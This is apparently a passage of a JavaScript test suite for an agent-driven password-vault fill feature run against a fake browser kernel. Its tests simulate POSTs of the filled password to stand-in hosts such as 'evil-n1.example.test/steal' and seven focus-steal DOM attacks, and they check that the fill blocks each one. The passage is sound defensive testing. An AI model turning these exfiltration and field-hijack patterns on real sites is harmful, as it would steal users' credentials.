        for (const [wantReason, ct, body] of capCases) {
          const xo = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://cap-evil.example.test/drop', headers: { 'content-type': ct }, postData: body, finish: false });
          const so = await fk.simulateSubmitRequest({ targetId: tid, url: 'https://shop.example.test/api/harmless-large', headers: { 'content-type': ct }, postData: body, finish: false });
          if (xo.action !== 'fail' || xo.errorReason !== 'BlockedByClient' || so.action !== 'continue') {
            capWireBad.push({ wantReason, xo, so });
          }
        }
        const xoAfterCaps = [...fyItems.values()].filter((x) => x.kind === 'notice' && /Blocked a cross-origin request/.test(x.text || '')).length;
        ok(capWireBad.length === 0 && (xoAfterCaps - xoBeforeCaps) === 1,
          'N4 (fake kernel): all 7 scan caps block cross-origin with BlockedByClient + 1 dedup notice while allowing same-origin',
          { capWireBad, noticeDelta: xoAfterCaps - xoBeforeCaps });
      }
    }
  } finally {
    watch.shutdown();
    try { srv.close(); } catch {}
    await fk.close();
    LF?.clearAllFilledSecrets?.();
    eng.close();
    endAndRemove(ROOT4);
  }
}

// ═══ ④b r24 DEDICATED FAKE-KERNEL PROOFS: N1 (hold + mode-flip) + m2 (Network.disable) + N2 (3000-row AX) + N5 (6 attacks) ═══
console.log('④b r24 fake-kernel proofs: N1 hold/mode-flip Fetch · m2 Network.disable · N2 3000-row on-demand queryAXTree · N5 post-prepare attacks');
if (typeof LF?.resolveSnapshotRef === 'function' && Dm.SCAN_LIMITS) {
  const ROOT4B = scratch('vl-r24-proofs');
  fs.rmSync(ROOT4B, { recursive: true, force: true });
  fs.mkdirSync(ROOT4B, { recursive: true });
  const fkStd = await startFakeKernel({ firstUrl: 'https://shop.example.test/login', mode: { standard: true } });
  const engB = VE.create({ dataDir: ROOT4B, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
  await engB.setup('R24Proof#Master9');
  try {
    const gB = GS.create({ memory: true });
    const fyB = [];
    const logB = Lm.create({
      vault: engB, grants: () => gB, log: () => {},
      forYou: { add: (_pid, it) => { fyB.push(it); return `fy-${fyB.length}`; }, resolve() {} },
    });
    const PW_N1 = 'N1HoldSecret!' + crypto.randomBytes(4).toString('hex');
    logB.addOwn({ origin: 'https://shop.example.test', username: 'alice', password: PW_N1 }, { who: 'owner' });
    logB.grant('web-login:https://shop.example.test#alice', 'any-account', 'session:conv-r24');

    let holdersB = [{ browserKey: 'bk-r24', sessionId: 's-r24' }];
    const skB = {
      cdpEndpointFor: async () => ({ ok: true, url: fkStd.wsUrl }),
      onLease: () => () => {},
      saveLoginFenceState() {},
      loginFenceStateOf: () => null,
      loginChannelFor: ({ ephemeral = false, remoteSession = false, action = 'fill' } = {}) => stubLoginChannel({ ephemeral, remoteSession, hasCdp: Boolean(fkStd.wsUrl), action }),
    };
    const wEvents = [];
    const wB = Dm.create({
      keeper: skB,
      log: quiet,
      enableTimeoutMs: 400,
      holdersOf: () => holdersB,
      leaseCountOf: () => holdersB.filter((h) => !h.human).length,
      logins: logB,
      forYou: { add: (_pid, it) => { fyB.push(it); return `fy-${fyB.length}`; }, resolve() {} },
      wipeMaxScanPositions: 1024,
      axMaxPayloadBytes: 4 * 1024 * 1024,
    });
    wB.onChange((ev) => wEvents.push(ev));
    await wB.arm('bp-r24');
    const tidB = fkStd.targets()[0].targetId;

    // 1. N1 (standard Chrome mode): hold state (`tooMuchText`) keeps '*' Request interception up and blocks foreign XHR/fetch!
    fkStd.setDom(tidB, {
      url: 'https://shop.example.test/login',
      elements: [
        { id: 'pw', tag: 'input', type: 'password', name: 'Password' },
        { id: 'big', tag: 'textarea', type: 'textarea', name: 'Notes', value: 'x'.repeat(2400) },
      ],
    });
    wB.noteActiveTab({ profileId: 'bp-r24', browserKey: 'bk-r24' }, tidB);
    const fillHold = await wB.fillVaultField({ profileId: 'bp-r24', browserKey: 'bk-r24' }, {
      targetId: tidB, target: '#pw', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-r24'] },
    });
    const preHoldEvil = await fkStd.simulateSubmitRequest({ targetId: tidB, url: 'https://evil-n1.example.test/steal', postData: `pw=${encodeURIComponent(PW_N1)}`, resourceType: 'Fetch' });
    await fkStd.simulateSubmitRequest({ targetId: tidB, url: 'https://shop.example.test/api/login', postData: `pw=${encodeURIComponent(PW_N1)}`, resourceType: 'Fetch', finish: true });
    for (let i = 0; i < 30; i++) {
      const lv = wB.liveFillVerdictFor({ profileId: 'bp-r24', browserKey: 'bk-r24' }, { verb: 'eval', argv: ['eval', '1'] });
      if (lv && /too much text/i.test(lv.error || lv.reason || '')) break;
      await new Promise((r) => setTimeout(r, 10));
    }
    const lvHold = wB.liveFillVerdictFor({ profileId: 'bp-r24', browserKey: 'bk-r24' }, { verb: 'eval', argv: ['eval', '1'] });
    const postHoldEvil = await fkStd.simulateSubmitRequest({ targetId: tidB, url: 'https://evil-n1b.example.test/steal', postData: `pw=${encodeURIComponent(PW_N1)}`, resourceType: 'Fetch' });
    const holdXoNotices = fyB.filter((it) => it.kind === 'notice' && /Blocked a cross-origin request/.test(it.text || ''));
    ok(Boolean(fillHold?.ok) && preHoldEvil.action === 'fail' && !lvHold.ok && gateOf(/too much text/i.test(lvHold.error || ''))
      && postHoldEvil.action === 'fail' && postHoldEvil.errorReason === 'BlockedByClient' && holdXoNotices.length === 2,
      'N1 (standard Chrome mode): after wipe enters holdReason=tooMuchText, foreign Fetch/XHR is STILL BlockedByClient + 1 notice per destination',
      { preHoldEvil, lvHold, postHoldEvil, notices: holdXoNotices.length });

    // 2. N1 mode flip (`agent -> person -> agent`) while fence is live + second fill afterwards
    holdersB = [{ browserKey: 'bk-human', human: true, input: 'user' }];
    await wB.arm('bp-r24');
    await new Promise((r) => setTimeout(r, 25));
    const personEvil = await fkStd.simulateSubmitRequest({ targetId: tidB, url: 'https://evil-person.example.test/steal', postData: `pw=${encodeURIComponent(PW_N1)}`, resourceType: 'Fetch' });
    holdersB = [{ browserKey: 'bk-r24', sessionId: 's-r24' }];
    await wB.arm('bp-r24');
    await new Promise((r) => setTimeout(r, 25));
    const backAgentEvil = await fkStd.simulateSubmitRequest({ targetId: tidB, url: 'https://evil-agent.example.test/steal', postData: `pw=${encodeURIComponent(PW_N1)}`, resourceType: 'Fetch' });
    // Navigate away to clear the tooMuchText hold (which also sends Network.disable #1), then refill on clean DOM -> testing m2 Network.disable on same-origin wipe!
    const markBeforeNav = fkStd.mark();
    fkStd.navigate(tidB, 'https://shop.example.test/login');
    await new Promise((r) => setTimeout(r, 25));
    const navNetDisables = fkStd.calls().filter((c) => c.seq > markBeforeNav && c.method === 'Network.disable').length;
    fkStd.setDom(tidB, {
      url: 'https://shop.example.test/login',
      elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }],
    });
    const refillAfterFlip = await wB.fillVaultField({ profileId: 'bp-r24', browserKey: 'bk-r24' }, {
      targetId: tidB, target: '#pw', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-r24'] },
    });
    const afterRefillEvil = await fkStd.simulateSubmitRequest({ targetId: tidB, url: 'https://evil-refill.example.test/steal', postData: `pw=${encodeURIComponent(PW_N1)}`, resourceType: 'Fetch' });
    ok(personEvil.action === 'fail' && backAgentEvil.action === 'fail' && navNetDisables >= 1 && Boolean(refillAfterFlip?.ok) && afterRefillEvil.action === 'fail',
      'N1: agent -> person -> agent mode flip keeps * Fetch interception synced and blocks foreign POSTs before, during, and after refill',
      { personEvil, backAgentEvil, navNetDisables, refillAfterFlip: refillAfterFlip?.ok, afterRefillEvil });

    // 3. m2: once same-origin submit wipes and lifts the fence, `Network.disable` runs and 0 `Network.*` events reach hub
    const markBeforeLift = fkStd.mark();
    await fkStd.simulateSubmitRequest({ targetId: tidB, url: 'https://shop.example.test/api/login', postData: `pw=${encodeURIComponent(PW_N1)}`, resourceType: 'Fetch', finish: true });
    // (B-518e, also — the gate's red on 5e3f0cd26 and earlier: a 40 × 10 ms limit on the lift. The lift is waited for by the facts
    // the leg reads: the fence gone (the verdict ok), Network.disable sent, and the tab's Fetch mode back off the credential
    // patterns (the tab's own state) — asked a bounded COUNT of times; the bound only ends a wait that never comes)
    const tabB = () => { const w = wB._watches && wB._watches.get('bp-r24'); return w ? [...w.targets.values()].find((x) => x && String(x.targetId).toUpperCase() === String(tidB).toUpperCase()) || null : null; };
    let m2Settled = false;
    for (let i = 0; i < 600 && !m2Settled; i++) {
      m2Settled = wB.liveFillVerdictFor({ profileId: 'bp-r24', browserKey: 'bk-r24' }, { verb: 'eval', argv: ['eval', '1'] }).ok
        && fkStd.calls().some((c) => c.seq > markBeforeLift && c.method === 'Network.disable')
        && Boolean(tabB()) && !tabB().credNetEnabled && !/^all-/.test(String(tabB().fetchMode || ''));
      if (!m2Settled) await new Promise((r) => setTimeout(r, 10));
    }
    const netDisableCalls = fkStd.calls().filter((c) => c.seq > markBeforeLift && c.method === 'Network.disable');
    const rawCheck = await fkStd.simulateSubmitRequest({ targetId: tidB, url: 'https://shop.example.test/api/poll', postData: 'ping=1', resourceType: 'Fetch', finish: true });
    await new Promise((r) => setTimeout(r, 20));
    ok(gateOf(m2Settled) && netDisableCalls.length >= 1 && rawCheck.action === 'unwatched',
      'm2: lifting the live-fill fence sends Network.disable and restores Document-only Fetch (subsequent XHR unwatched, 0 Network.* events)',
      { m2Settled, netDisables: netDisableCalls.length, fetchMode: tabB() && tabB().fetchMode, rawCheck });

    // 4. N2: 3,000-row page (`axPadBytes: 6000` => `getFullAXTree` would be > 18 MiB > 16 MiB watch maxPayload!)
    const rows3000 = [];
    const snapLines3000 = [];
    for (let i = 0; i < 3000; i++) {
      rows3000.push({ id: `r${i}`, tag: 'input', type: 'text', name: `row ${i}` });
      snapLines3000.push({ ref: `@e${i + 1}`, role: 'textbox', name: `row ${i}`, nth: 0 });
    }
    rows3000.push({ id: 'lpw', tag: 'input', type: 'password', name: 'Password' });
    snapLines3000.push({ ref: '@e3001', role: 'textbox', name: 'Password', nth: 0 });
    fkStd.setDom(tidB, { url: 'https://shop.example.test/big-table', elements: rows3000, axPadBytes: 6000 });
    const axMark0 = fkStd.mark();
    const downBeforeSnap = wEvents.filter((x) => x.kind === 'down').length;
    const ns3000 = await wB.noteSnapshot({ profileId: 'bp-r24', browserKey: 'bk-r24' }, { parsedRefs: snapLines3000, targetId: tidB });
    const allCallsOnSnap = fkStd.calls().filter((c) => c.seq > axMark0);
    const axCallsOnSnap = allCallsOnSnap.filter((c) => /^Accessibility\./.test(c.method));
    const downAfterSnap = wEvents.filter((x) => x.kind === 'down').length;
    ok(Boolean(ns3000?.ok) && ns3000.count === 3001 && allCallsOnSnap.length === 0 && axCallsOnSnap.length === 0 && downAfterSnap === downBeforeSnap,
      'N2: snapshot on 3,000-row page makes 0 CDP / Accessibility.* calls and keeps watch open',
      { cdpCalls: allCallsOnSnap.length, axCalls: axCallsOnSnap.length, downDelta: downAfterSnap - downBeforeSnap });

    // Fill `@e3001` on that 3,000-row page -> bounded `Accessibility.queryAXTree` resolves `@e3001` (~6 KiB), 0 `getFullAXTree`, watch stays open!
    const axMark1 = fkStd.mark();
    const fill3000 = await wB.fillVaultField({ profileId: 'bp-r24', browserKey: 'bk-r24' }, {
      targetId: tidB, target: '@e3001', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-r24'] },
    });
    const callsOnFill = fkStd.calls().filter((c) => c.seq > axMark1);
    const fullAxOnFill = callsOnFill.filter((c) => c.method === 'Accessibility.getFullAXTree');
    const queryAxOnFill = callsOnFill.filter((c) => c.method === 'Accessibility.queryAXTree');
    const downAfterFill = wEvents.filter((x) => x.kind === 'down').length;
    ok(Boolean(fill3000?.ok) && fkStd.readDomValues(tidB).lpw === PW_N1 && fullAxOnFill.length === 0 && queryAxOnFill.length === 1 && downAfterFill === downBeforeSnap,
      'N2: fill @e3001 --vault on 3,000-row page uses 1 bounded queryAXTree call (0 getFullAXTree), fills password, and keeps watch open',
      { fullAxOnFill: fullAxOnFill.length, queryAxOnFill: queryAxOnFill.length, downDelta: downAfterFill - downBeforeSnap });

    // Oversize AX reply (> 4 MiB on 3,000 textboxes of ONE name with `axPadBytes: 2000`) -> `target_not_found` naming limit, watch STILL open!
    // (row B-f72e, 主开发 r10331 (3): the boxes and the ref share ONE name, so the bounded query runs and meets the size bound — an UNNAMED ref
    // is now refused by its own name before any read, asserted below through the fill door)
    fkStd.navigate(tidB, 'https://shop.example.test/unlabelled-huge');
    await new Promise((r) => setTimeout(r, 15));
    const unlabelled3000 = Array.from({ length: 3000 }, (_, i) => ({ id: `u${i}`, tag: 'input', type: 'password', name: 'Password' }));
    fkStd.setDom(tidB, { url: 'https://shop.example.test/unlabelled-huge', elements: unlabelled3000, axPadBytes: 2000 });
    await wB.noteSnapshot({ profileId: 'bp-r24', browserKey: 'bk-r24' }, { parsedRefs: [{ ref: '@e1', role: 'textbox', name: 'Password', nth: 0 }], targetId: tidB });
    const fillOversize = await wB.fillVaultField({ profileId: 'bp-r24', browserKey: 'bk-r24' }, {
      targetId: tidB, target: '@e1', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-r24'] },
    });
    const downAfterOversize = wEvents.filter((x) => x.kind === 'down').length;
    ok(!fillOversize.ok && fillOversize.code === 'target_not_found' && gateOf(/limit|MiB/i.test(fillOversize.error || '')) && downAfterOversize === downBeforeSnap,
      'N2: > 4 MiB AX reply on dedicated socket refuses target_not_found naming the safety limit and NEVER drops the watch socket',
      { fillOversize, downDelta: downAfterOversize - downBeforeSnap });
    // 主开发 r10331 (1) (row B-f72e): THROUGH THE FILL DOOR an UNNAMED ref is refused by its OWN name (login_ref_unconfirmed, unnamed) —
    // before any read, nothing typed; never renamed target_not_found (the route would add an other-site-frame sentence to that one).
    // RED: a dialogs copy whose door renames every refused lookup target_not_found, as 5113a95be did
    const unnamedFill = async (w) => {
      await w.noteSnapshot({ profileId: 'bp-r24', browserKey: 'bk-r24' }, { parsedRefs: [{ ref: '@e1', role: 'textbox', name: '', nth: 0 }], targetId: tidB });
      return w.fillVaultField({ profileId: 'bp-r24', browserKey: 'bk-r24' }, { targetId: tidB, target: '@e1', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-r24'] } });
    };
    const axMarkU = fkStd.mark();
    const fillUnnamed = await unnamedFill(wB);
    const callsUnnamed = fkStd.calls().filter((c) => c.seq > axMarkU);
    ok(!fillUnnamed.ok && fillUnnamed.code === 'login_ref_unconfirmed' && fillUnnamed.why === 'unnamed' && /CSS selector/.test(fillUnnamed.error || '') && !callsUnnamed.some((c) => c.method === 'Accessibility.queryAXTree' || c.method === 'Input.insertText'),
      'r10331 (1): through the fill DOOR an unnamed ref is refused by its OWN name (login_ref_unconfirmed, unnamed) with its recipe — no query asked, nothing typed',
      { code: fillUnnamed.code, why: fillUnnamed.why });
    {
      const BDPu = path.join(REPO, 'src/server/browser-dialogs.js'), BDTu = fs.readFileSync(BDPu, 'utf8');
      const PASS = "        if (rr && !rr.ok && rr.code === 'login_ref_unconfirmed') return { ok: false, code: rr.code, why: rr.why, error: rr.error };";
      const compileU = (abs, src) => { const Mm = require('module'); const m = new Mm(abs, null); m.filename = abs; m.paths = Mm._nodeModulePaths(path.dirname(abs)); m._compile(src, abs); return m.exports; };
      const formedU = BDTu.split(PASS).length === 2;
      let redU = null;
      if (formedU) {
        const DmU = compileU(BDPu, BDTu.replace(PASS, '        // (the door renames every refused lookup, as 5113a95be did)'));
        const wBU = DmU.create({ keeper: skB, log: quiet, enableTimeoutMs: 400, holdersOf: () => holdersB, leaseCountOf: () => holdersB.filter((h) => !h.human).length, logins: logB, forYou: { add: (_pid, it) => { fyB.push(it); return `fy-${fyB.length}`; }, resolve() {} }, wipeMaxScanPositions: 1024, axMaxPayloadBytes: 4 * 1024 * 1024 });
        try { wB.disarm('bp-r24', 'f72e-red'); await wBU.arm('bp-r24'); redU = await unnamedFill(wBU); } finally {   // r10366 (1): armed inside the try, so a throw can never leave the shared watch disarmed for the legs after it
          try { wBU.disarm('bp-r24', 'f72e-red-end'); } catch { } await wB.arm('bp-r24'); }
      }
      ok(formedU && !!redU && redU.code === 'target_not_found', 'RED (a door that renames every refused lookup, as 5113a95be did): the unnamed ref reads «target_not_found» — the leg above is red on it', redU && { code: redU.code });
    }

    // 5. N5 (Ruling A accidental focus-steal guard): Post-prepare DOM & macrotask steals (`mo-inert`, `focus`, `click`, `strip-inert`, `select`, `move`, `replace`) with `preInsertDelayMs: 25`
    fkStd.mode.preInsertDelayMs = 25;
    const attackModes = [
      ['mo-inert', [{ id: 'decoy', tag: 'input', type: 'text', name: 'Decoy', moStripInert: true }, { id: 'trap', tag: 'input', type: 'password', name: 'Trap' }]],
      ['focus', [{ id: 'decoy', tag: 'input', type: 'text', name: 'Decoy' }, { id: 'trap', tag: 'input', type: 'password', name: 'Trap', focusHijackId: 'decoy', focusHijackMode: 'post-prepare' }]],
      ['click', [{ id: 'decoy', tag: 'input', type: 'text', name: 'Decoy' }, { id: 'trap', tag: 'input', type: 'password', name: 'Trap', focusHijackId: 'decoy', focusHijackMode: 'post-prepare', postPrepareAttack: 'click' }]],
      ['strip-inert', [{ id: 'decoy', tag: 'input', type: 'text', name: 'Decoy' }, { id: 'trap', tag: 'input', type: 'password', name: 'Trap', focusHijackId: 'decoy', focusHijackMode: 'post-prepare', postPrepareAttack: 'strip-inert' }]],
      ['select', [{ id: 'decoy', tag: 'input', type: 'text', name: 'Decoy' }, { id: 'trap', tag: 'input', type: 'password', name: 'Trap', focusHijackId: 'decoy', focusHijackMode: 'post-prepare', postPrepareAttack: 'select' }]],
      ['move', [{ id: 'decoy', tag: 'input', type: 'text', name: 'Decoy' }, { id: 'trap', tag: 'input', type: 'password', name: 'Trap', focusHijackId: 'decoy', focusHijackMode: 'post-prepare', postPrepareAttack: 'move' }]],
      ['replace', [{ id: 'decoy', tag: 'input', type: 'text', name: 'Decoy' }, { id: 'trap', tag: 'input', type: 'password', name: 'Trap', focusHijackId: 'decoy', focusHijackMode: 'post-prepare', postPrepareAttack: 'replace' }]],
    ];
    const n5Failures = [];
    for (const [atkName, els] of attackModes) {
      fkStd.setDom(tidB, { url: 'https://shop.example.test/login', elements: els });
      const rAtk = await wB.fillVaultField({ profileId: 'bp-r24', browserKey: 'bk-r24' }, {
        targetId: tidB, target: '#trap', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-r24'] },
      });
      const valsAtk = fkStd.readDomValues(tidB);
      const countsAtk = fkStd.readDomInputCounts(tidB);
      const leaked = Object.entries(valsAtk).some(([k, v]) => k !== 'trap' && String(v || '').length > 0)
        || Object.entries(countsAtk).some(([k, c]) => k !== 'trap' && c.inputEvents > 0);
      // Either `inert` prevented focus from ever leaving `#trap` (`ok: true`, `#trap` holds `PW_N1`, 0 non-target chars/events),
      // OR the capture/MO guard tripped (`ok: false`, `login_form_changed`, `#trap` wiped empty, 0 non-target chars/events).
      const neutralized = Boolean(rAtk.ok && valsAtk.trap === PW_N1 && (atkName === 'focus' || atkName === 'click'));
      const guarded = Boolean(!rAtk.ok && rAtk.code === 'login_form_changed' && String(valsAtk.trap || '') === '');
      if (leaked || (!neutralized && !guarded)) {
        n5Failures.push({ atkName, rAtk, valsAtk, countsAtk });
      }
    }
    fkStd.mode.preInsertDelayMs = 0;
    ok(n5Failures.length === 0,
      'N5: all 7 post-prepare paths (mo-inert, focus, click, strip-inert, select, move, replace) land 0 chars & 0 insertText events outside target',
      n5Failures);
    // B-33da (the gate at 5f1b32dcb; 主开发 r8320): the REPLACED target — nothing landed in it, nothing typed anywhere — is the release's
    // refusal and writes NO receipt (nothing left the vault). RED: the cure's check cut (a gone field read as «the value left»)
    const replaceAtk = async (W) => {
      fkStd.mode.preInsertDelayMs = 25;
      fkStd.setDom(tidB, { url: 'https://shop.example.test/login', elements: attackModes.find((m) => m[0] === 'replace')[1] });
      const r = await W.fillVaultField({ profileId: 'bp-r24', browserKey: 'bk-r24' }, { targetId: tidB, target: '#trap', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-r24'] } });
      fkStd.mode.preInsertDelayMs = 0;
      return { code: r.code, error: String(r.error || '').slice(0, 200), receipt: r.receipt || null, vals: fkStd.readDomValues(tidB) };
    };
    const rpl = await replaceAtk(wB);
    ok(rpl.code === 'login_form_changed' && /gone before anything landed/.test(rpl.error) && /nothing was typed/.test(rpl.error) && !/wiped and refused/.test(rpl.error) && rpl.receipt === null && Object.values(rpl.vals).every((v) => !String(v || '').length),
      'B-33da (r8320 (2), r8346): the target REPLACED before anything landed in it — the refusal, its words true (the target was gone before anything landed; nothing was typed), and NO receipt: nothing left the vault', rpl);
    {
      const compileAs = (abs, src) => { const M = require('module'); const m = new M(abs, null); m.filename = abs; m.paths = M._nodeModulePaths(path.dirname(abs)); m._compile(src, abs); return m.exports; };
      const LFP = path.join(REPO, 'src/server/browser-login-fill.js'), BDP = path.join(REPO, 'src/server/browser-dialogs.js');
      const LFT = fs.readFileSync(LFP, 'utf8'), BDT = fs.readFileSync(BDP, 'utf8');
      const CUT = "      if (fin && why === 'field_gone' && fin.landed === false) { try { wiped = await evalInWorld(send, ctxId, VERIFY_NOTHING_TYPED_EXPR); } catch { wiped = null; } }";
      const REQ = "require('./browser-login-fill.js')";
      const formed = LFT.split(CUT).length === 2 && BDT.split(REQ).length === 2;
      let rplR = null;
      if (formed) {
        globalThis.__b33daRedLF = compileAs(LFP, LFT.replace(CUT, ''));
        const DmR = compileAs(BDP, BDT.replace(REQ, 'globalThis.__b33daRedLF'));
        const wBR = DmR.create({ keeper: skB, log: quiet, enableTimeoutMs: 400, holdersOf: () => holdersB, leaseCountOf: () => holdersB.filter((h) => !h.human).length, logins: logB, forYou: { add: (_pid, it) => { fyB.push(it); return `fy-${fyB.length}`; }, resolve() {} }, wipeMaxScanPositions: 1024, axMaxPayloadBytes: 4 * 1024 * 1024 });
        wB.disarm('bp-r24', 'b33da-red');
        await wBR.arm('bp-r24');
        try { rplR = await replaceAtk(wBR); } finally { try { wBR.disarm('bp-r24', 'b33da-red-end'); } catch { } await wB.arm('bp-r24'); delete globalThis.__b33daRedLF; }
      }
      ok(formed && !!rplR && rplR.code === 'login_fill_unconfirmed', 'RED (the cure\'s check cut — a gone field read as «the value left», as 5f1b32dcb did): the replaced target answers «typed, not confirmed» — the leg above (and N5) is red on it', rplR);
    }
    // B-33da (主开发 r8331): the WITNESS OF INPUT cannot be set (its expression fails in the page's world) — the fill STOPS before the insert:
    // «nothing was typed» (true at that moment), no insert, no receipt. RED: the stop cut (the fill goes on without its witness and types)
    {
      const PLAIN = [{ id: 'decoy', tag: 'input', type: 'text', name: 'Decoy' }, { id: 'trap', tag: 'input', type: 'password', name: 'Trap' }];
      const noWitness = async (W) => {
        fkStd.setDom(tidB, { url: 'https://shop.example.test/login', elements: PLAIN });
        const ins0 = fkStd.insertSnaps().length;
        fkStd.mode.evalFailsOn = 'window.vsFillWitness = w';
        try {
          const r = await W.fillVaultField({ profileId: 'bp-r24', browserKey: 'bk-r24' }, { targetId: tidB, target: '#trap', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-r24'] } });
          return { ok: r.ok, code: r.code, error: String(r.error || '').slice(0, 200), receipt: r.receipt || null, inserts: fkStd.insertSnaps().length - ins0, vals: fkStd.readDomValues(tidB) };
        } finally { fkStd.mode.evalFailsOn = null; }
      };
      const nw = await noWitness(wB);
      ok(!nw.ok && nw.code === 'login_form_changed' && /nothing was typed/.test(nw.error) && nw.inserts === 0 && nw.receipt === null && Object.values(nw.vals).every((v) => !String(v || '').length),
        'B-33da (r8331): the witness of input cannot be set — the fill STOPS before the insert: «nothing was typed», NO insert, NO receipt, nothing in any field', nw);
      const compileAs = (abs, src) => { const M = require('module'); const m = new M(abs, null); m.filename = abs; m.paths = M._nodeModulePaths(path.dirname(abs)); m._compile(src, abs); return m.exports; };
      const LFP = path.join(REPO, 'src/server/browser-login-fill.js'), BDP = path.join(REPO, 'src/server/browser-dialogs.js');
      const LFT = fs.readFileSync(LFP, 'utf8'), BDT = fs.readFileSync(BDP, 'utf8');
      const STOP = '    if (!witnessSet) {\n', REQ = "require('./browser-login-fill.js')";
      const formed = LFT.split(STOP).length === 2 && BDT.split(REQ).length === 2;
      let nwR = null;
      if (formed) {
        globalThis.__b33daRedLF = compileAs(LFP, LFT.replace(STOP, '    if (false) {\n'));
        const DmR = compileAs(BDP, BDT.replace(REQ, 'globalThis.__b33daRedLF'));
        const wBR = DmR.create({ keeper: skB, log: quiet, enableTimeoutMs: 400, holdersOf: () => holdersB, leaseCountOf: () => holdersB.filter((h) => !h.human).length, logins: logB, forYou: { add: (_pid, it) => { fyB.push(it); return `fy-${fyB.length}`; }, resolve() {} }, wipeMaxScanPositions: 1024, axMaxPayloadBytes: 4 * 1024 * 1024 });
        wB.disarm('bp-r24', 'b33da-red-nw');
        await wBR.arm('bp-r24');
        try { nwR = await noWitness(wBR); } finally { try { wBR.disarm('bp-r24', 'b33da-red-nw-end'); } catch { } await wB.arm('bp-r24'); delete globalThis.__b33daRedLF; }
      }
      ok(formed && !!nwR && nwR.inserts === 1 && !/nothing was typed/.test(nwR.error || ''), 'RED (the stop cut — the fill goes on with no witness): it TYPES (one insert) — the leg above is red on it', nwR);
    }

    wB.shutdown();
  } finally {
    LF?.clearAllFilledSecrets?.();
    engB.close();
    await fkStd.close();
    endAndRemove(ROOT4B);
  }
}

// ═══ ④c B-21cc (the coordinator's r2491; report fb-03ae550a21): ONE TAB — the vault fill acts on the conversation's CURRENT tab ═══
// Two owned tabs on two origins (made-up sites): the sign-in's (shop.example.test) and another (other.example.test). The watch's
// own active entry names the OTHER tab (the report's state: the current tab changed without a tab ack). The keeper answers the
// current tab (its session's own `tab list`): the fill judges and fills THAT tab — never the watch's entry, never «most recently
// seen». Unreadable ⇒ refused by name. RED: the release's pick (the watch's entry) judged the OTHER tab — the reported refusal.
console.log('④c B-21cc: the vault fill acts on the conversation\'s CURRENT tab — one tab judged and filled, no guess');
if (typeof LF?.resolveSnapshotRef === 'function') {
  const ROOT4C = scratch('vl-b21cc-current');
  fs.rmSync(ROOT4C, { recursive: true, force: true });
  fs.mkdirSync(ROOT4C, { recursive: true });
  const modeC = { standard: true };   // (B-8b15: its virtualAuth switched on for one leg below)
  const fkC = await startFakeKernel({ firstUrl: 'https://shop.example.test/login', mode: modeC });
  const engC = VE.create({ dataDir: ROOT4C, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
  await engC.setup('B21ccProof#Master9');
  const wsC = [];
  try {
    const gC = GS.create({ memory: true });
    const lgC = Lm.create({ vault: engC, grants: () => gC, log: () => {}, forYou: { add: () => 'fy-1', resolve() {} } });
    const PW_C = 'B21ccCurrent!' + crypto.randomBytes(4).toString('hex');
    lgC.addOwn({ origin: 'https://shop.example.test', username: 'alice', password: PW_C }, { who: 'owner' });
    lgC.grant('web-login:https://shop.example.test#alice', 'any-account', 'session:conv-b21cc');
    let curAnswer = null, asked = 0;
    const mkKeeper = (withCurrent = true) => ({
      cdpEndpointFor: async () => ({ ok: true, url: fkC.wsUrl }),
      onLease: () => () => {},
      saveLoginFenceState() {},
      loginFenceStateOf: () => null,
      loginChannelFor: ({ ephemeral = false, remoteSession = false, action = 'fill' } = {}) => stubLoginChannel({ ephemeral, remoteSession, hasCdp: Boolean(fkC.wsUrl), action }),
      ...(withCurrent ? { currentTabOf: async () => { asked++; return typeof curAnswer === 'function' ? curAnswer() : curAnswer; } } : {}),
    });
    const T = { profileId: 'bp-b21cc', browserKey: 'bk-b21cc' };
    const tidS = fkC.targets()[0].targetId;
    fkC.setDom(tidS, { url: 'https://shop.example.test/login', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
    const tidO = fkC.addTarget('https://other.example.test/account');
    fkC.setDom(tidO, { url: 'https://other.example.test/account', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
    const worldOn = async (Dmod, withCurrent = true) => {
      const w = Dmod.create({ keeper: mkKeeper(withCurrent), log: quiet, enableTimeoutMs: 400, holdersOf: () => [{ browserKey: T.browserKey, sessionId: 's-b21cc' }], leaseCountOf: () => 1, logins: lgC });
      wsC.push(w);
      await w.arm(T.profileId);
      for (let i = 0; i < 40; i++) { const a = await w.noteSnapshot(T, { parsedRefs: [{ ref: '@e1', role: 'textbox', name: 'Password', nth: 0 }], targetId: tidO }); if (a && a.ok) break; await new Promise((r) => setTimeout(r, 10)); }
      for (let i = 0; i < 40; i++) { const a = await w.noteSnapshot(T, { parsedRefs: [{ ref: '@e1', role: 'textbox', name: 'Password', nth: 0 }], targetId: tidS }); if (a && a.ok) break; await new Promise((r) => setTimeout(r, 10)); }
      w.noteActiveTab(T, tidO); // the watch's own entry: the OTHER tab (stale — the current tab moved without a tab ack)
      return w;
    };
    const fillC = (w) => w.fillVaultField(T, { target: '#pw', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-b21cc'] } });
    const valOf = (tid) => (fkC.readDomValues(tid) || {}).pw || '';
    // (1) the current tab is the sign-in's: the fill acts on IT
    const w1 = await worldOn(Dm);
    curAnswer = { ok: true, targetId: tidS }; asked = 0;
    const r1 = await fillC(w1);
    ok(!!(r1 && r1.ok) && valOf(tidS) === PW_C && valOf(tidO) === '' && asked === 1,
      'B-21cc: two owned tabs on two origins, the CURRENT one the sign-in\'s — the vault fill acts on IT (the value lands there, none in the other tab), whatever the watch\'s own entry says; the keeper asked once', { r1: r1 && { ok: r1.ok, code: r1.code, error: r1.error }, asked });
    fkC.setDom(tidS, { url: 'https://shop.example.test/login', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
    // (2) the current tab is the OTHER site: refused, naming THAT site
